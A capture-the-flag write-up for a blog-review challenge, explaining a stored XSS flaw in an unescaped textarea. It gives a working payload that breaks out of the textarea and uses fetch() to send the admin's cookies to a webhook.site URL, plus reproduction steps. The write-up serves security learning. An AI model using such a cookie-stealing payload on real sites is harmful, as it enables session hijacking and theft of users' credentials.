# Challenge `Go on and censor my posts` writeup

- **Vulnerability:** What type of vulnerability is being exploited
    Stored Cross-Site Scripting (XSS) improper sanitization of input
  
- **Where:** Where is the vulnerability present
    On the field `Content` of Add a new blogpost for review
  
- **Impact:** What results of exploiting this vulnerability
    Allows execution of arbitrary JavaScript in the admin's browser context. This violates **confidentiality** by exfiltrating the admin's session cookies, including the `SECRET` flag and could lead to potencially **integrity** problems.

- **NOTE:** Any other observation
    This is a Stored XSS attack (also called Persistent XSS) where the malicious payload is stored in the application's database and later executed when retrieved. The vulnerability exists because the content is placed inside a `<textarea>` element without proper escaping, allowing an attacker to break out of the textarea context and execute any script in the admin's browser.

## Steps to reproduce

1. Navigate to the blog application's main page

2. In the "Add a new blogpost for review" section, create a new blog post with:
   - **Title**: Any text
   - **Content**: 
   ```html
   </textarea><script>fetch('https://webhook.site/157b162b-c2d4-4849-a699-172956953fdb/?c='+document.cookie)</script>
   ```

3. Click `Create Post` to submit the blog post

4. The application redirects to an edit page showing your post content inside an empty `<textarea>` element

5. Click `Update post and send it for admin review` to trigger the admin review process

6. Wait approximately 5 seconds for the automated admin review

7. Check your webhook.site URL (on my case [https://webhook.site/157b162b-c2d4-4849-a699-172956953fdb/](https://webhook.site/157b162b-c2d4-4849-a699-172956953fdb/))

8. The Admin was successfully redirected to our URL and we can catch their GET request and see his cooki on Query strings.